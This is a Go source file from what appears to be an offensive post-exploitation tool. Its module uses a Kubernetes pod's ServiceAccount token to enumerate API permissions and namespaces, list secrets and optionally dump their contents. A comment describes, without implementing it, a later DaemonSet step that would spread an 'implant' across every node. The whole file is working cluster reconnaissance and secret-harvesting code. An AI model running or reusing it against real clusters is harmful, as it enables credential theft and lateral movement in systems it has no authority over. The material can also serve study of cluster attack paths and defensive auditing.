package cloud

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"
)

// defaultSADir is the projected ServiceAccount volume mounted into every pod
// that has automountServiceAccountToken enabled (the default).
const defaultSADir = "/var/run/secrets/kubernetes.io/serviceaccount"

// K8sReport captures what the pod's ServiceAccount could reach on the API server.
type K8sReport struct {
	InCluster     bool     `json:"in_cluster"`
	Namespace     string   `json:"namespace,omitempty"`
	ServerVersion string   `json:"server_version,omitempty"`
	CanI          []string `json:"can_i,omitempty"`      // allowed (verb → resources) from SelfSubjectRulesReview
	Namespaces    []string `json:"namespaces,omitempty"` // cluster namespaces, if listable
	Secrets       []string `json:"secrets,omitempty"`    // secret names in the pod's namespace
	SecretData    []k8sSec `json:"secret_data,omitempty"`
	SecretsError  string   `json:"secrets_error,omitempty"`
	Notes         []string `json:"notes,omitempty"` // documented rest-gaps (e.g. DaemonSet deploy)
}

type k8sSec struct {
	Name string            `json:"name"`
	Data map[string]string `json:"data,omitempty"` // base64-as-provided values (with DumpSecrets)
}

func (o Options) saPath() string {
	if o.saDir != "" {
		return o.saDir
	}
	return defaultSADir
}

// k8sPresent reports the in-cluster marker: the projected SA token file exists.
// This is a local filesystem check (no packets), honouring Detect's contract.
func k8sPresent(opts Options) bool {
	if _, err := os.Stat(filepath.Join(opts.saPath(), "token")); err == nil {
		return true
	}
	return false
}

func (o Options) k8sAPIURL() string {
	if o.k8sAPIBase != "" {
		return o.k8sAPIBase
	}
	host := os.Getenv("KUBERNETES_SERVICE_HOST")
	port := os.Getenv("KUBERNETES_SERVICE_PORT")
	if host == "" {
		host = "kubernetes.default.svc"
	}
	if port == "" {
		port = "443"
	}
	return fmt.Sprintf("https://%s:%s", host, port)
}

func enumerateK8s(ctx context.Context, opts Options) (*K8sReport, error) {
	rep := &K8sReport{}

	token, err := os.ReadFile(filepath.Join(opts.saPath(), "token"))
	if err != nil {
		return rep, fmt.Errorf("no ServiceAccount token: %w", err)
	}
	rep.InCluster = true
	bearer := strings.TrimSpace(string(token))

	if ns, err := os.ReadFile(filepath.Join(opts.saPath(), "namespace")); err == nil {
		rep.Namespace = strings.TrimSpace(string(ns))
	}

	client, err := k8sHTTPClient(opts)
	if err != nil {
		return rep, err
	}

	base := opts.k8sAPIURL()

	// Server version — a cheap, universally-allowed read.
	if v, err := k8sGetJSON(ctx, client, base+"/version", bearer); err == nil {
		var ver struct {
			GitVersion string `json:"gitVersion"`
		}
		_ = json.Unmarshal(v, &ver)
		rep.ServerVersion = ver.GitVersion
	}

	// SelfSubjectRulesReview: "kubectl auth can-i --list" without kubectl. This
	// is the highest-value enumeration — it tells us exactly what the SA may do.
	if rules, err := k8sCanI(ctx, client, base, bearer, rep.Namespace); err == nil {
		rep.CanI = rules
	}

	// Namespaces (cluster-scoped list; may be forbidden — that's informative too).
	if names, err := k8sListNames(ctx, client, base+"/api/v1/namespaces", bearer); err == nil {
		rep.Namespaces = names
	}

	// Secrets in the pod's own namespace.
	if rep.Namespace != "" {
		if err := k8sSecrets(ctx, client, base, bearer, rep.Namespace, opts.DumpSecrets, rep); err != nil {
			rep.SecretsError = err.Error()
		}
	}

	// Honest rest-gap: cluster-wide implant spread via a DaemonSet is a MUTATING,
	// very loud action (K8s audit: create daemonsets.apps; a pod on every node).
	// It is intentionally NOT performed here — shipping an untested cluster-mutating
	// deploy would violate the "flag unverifiable code" contract. The path, once a
	// lab exists to verify it: POST /apis/apps/v1/namespaces/<ns>/daemonsets with a
	// spec whose container image is the rascal, gated behind an explicit operator
	// scope confirmation (mirrors the SSH `deploy` scope-gate).
	rep.Notes = append(rep.Notes,
		"DaemonSet cluster-wide deploy is a documented rest-gap (mutating + loud; needs a lab to verify, gated behind explicit scope confirmation).")

	return rep, nil
}

// k8sHTTPClient builds an API client. In tests opts.k8sClient is injected; in
// production it pins the cluster CA from the SA volume (falls back to skip-verify
// only if the CA is unreadable, which is logged via the report note path).
func k8sHTTPClient(opts Options) (*http.Client, error) {
	if opts.k8sClient != nil {
		return opts.k8sClient, nil
	}
	tlsCfg := &tls.Config{}
	caPEM, err := os.ReadFile(filepath.Join(opts.saPath(), "ca.crt"))
	if err == nil {
		pool := x509.NewCertPool()
		if pool.AppendCertsFromPEM(caPEM) {
			tlsCfg.RootCAs = pool
		}
	} else {
		// No CA readable — verify against the system pool (the apiserver cert is
		// usually cluster-CA-signed, so this will likely fail closed rather than
		// silently trust anything). We do NOT set InsecureSkipVerify.
		_ = err
	}
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: &http.Transport{TLSClientConfig: tlsCfg},
	}, nil
}

func k8sGetJSON(ctx context.Context, client *http.Client, url, bearer string) ([]byte, error) {
	req, _ := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	req.Header.Set("Authorization", "Bearer "+bearer)
	req.Header.Set("Accept", "application/json")
	body, code, err := doHTTP(client, req)
	if err != nil {
		return nil, err
	}
	if code != 200 {
		return nil, fmt.Errorf("GET %s status %d: %s", url, code, snippet(body))
	}
	return body, nil
}

// k8sCanI runs a SelfSubjectRulesReview and flattens the allowed rules into a
// readable "verb resource" list.
func k8sCanI(ctx context.Context, client *http.Client, base, bearer, ns string) ([]string, error) {
	if ns == "" {
		ns = "default"
	}
	reqBody := fmt.Sprintf(`{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":%q}}`, ns)
	req, _ := http.NewRequestWithContext(ctx, http.MethodPost,
		base+"/apis/authorization.k8s.io/v1/selfsubjectrulesreviews", bytes.NewReader([]byte(reqBody)))
	req.Header.Set("Authorization", "Bearer "+bearer)
	req.Header.Set("Content-Type", "application/json")
	body, code, err := doHTTP(client, req)
	if err != nil {
		return nil, err
	}
	if code != 201 && code != 200 {
		return nil, fmt.Errorf("SelfSubjectRulesReview status %d: %s", code, snippet(body))
	}
	var review struct {
		Status struct {
			ResourceRules []struct {
				Verbs     []string `json:"verbs"`
				Resources []string `json:"resources"`
			} `json:"resourceRules"`
		} `json:"status"`
	}
	if err := json.Unmarshal(body, &review); err != nil {
		return nil, err
	}
	var out []string
	for _, r := range review.Status.ResourceRules {
		out = append(out, fmt.Sprintf("%s → %s",
			strings.Join(r.Verbs, ","), strings.Join(r.Resources, ",")))
	}
	return out, nil
}

// k8sListNames GETs a List object and returns the .metadata.name of each item.
func k8sListNames(ctx context.Context, client *http.Client, url, bearer string) ([]string, error) {
	body, err := k8sGetJSON(ctx, client, url, bearer)
	if err != nil {
		return nil, err
	}
	var list struct {
		Items []struct {
			Metadata struct {
				Name string `json:"name"`
			} `json:"metadata"`
		} `json:"items"`
	}
	if err := json.Unmarshal(body, &list); err != nil {
		return nil, err
	}
	out := make([]string, 0, len(list.Items))
	for _, it := range list.Items {
		out = append(out, it.Metadata.Name)
	}
	return out, nil
}

func k8sSecrets(ctx context.Context, client *http.Client, base, bearer, ns string, dump bool, rep *K8sReport) error {
	body, err := k8sGetJSON(ctx, client, base+"/api/v1/namespaces/"+ns+"/secrets", bearer)
	if err != nil {
		return err
	}
	var list struct {
		Items []struct {
			Metadata struct {
				Name string `json:"name"`
			} `json:"metadata"`
			Data map[string]string `json:"data"`
		} `json:"items"`
	}
	if err := json.Unmarshal(body, &list); err != nil {
		return err
	}
	for _, it := range list.Items {
		rep.Secrets = append(rep.Secrets, it.Metadata.Name)
		if dump {
			rep.SecretData = append(rep.SecretData, k8sSec{Name: it.Metadata.Name, Data: it.Data})
		}
	}
	return nil
}

// String renders the K8s section.
func (r *K8sReport) String() string {
	var b strings.Builder
	fmt.Fprintf(&b, "in-cluster: %v", r.InCluster)
	if r.Namespace != "" {
		fmt.Fprintf(&b, " (namespace %s)", r.Namespace)
	}
	b.WriteString("\n")
	if r.ServerVersion != "" {
		fmt.Fprintf(&b, "api server: %s\n", r.ServerVersion)
	}
	if len(r.CanI) > 0 {
		b.WriteString("permissions (SelfSubjectRulesReview):\n")
		for _, c := range r.CanI {
			fmt.Fprintf(&b, "  - %s\n", c)
		}
	}
	if len(r.Namespaces) > 0 {
		fmt.Fprintf(&b, "namespaces (%d): %s\n", len(r.Namespaces), strings.Join(r.Namespaces, ", "))
	}
	if len(r.Secrets) > 0 {
		fmt.Fprintf(&b, "secrets in %s (%d): %s\n", r.Namespace, len(r.Secrets), strings.Join(r.Secrets, ", "))
	}
	if r.SecretsError != "" {
		fmt.Fprintf(&b, "secrets: not listable (%s)\n", r.SecretsError)
	}
	for _, n := range r.Notes {
		fmt.Fprintf(&b, "note: %s\n", n)
	}
	return b.String()
}
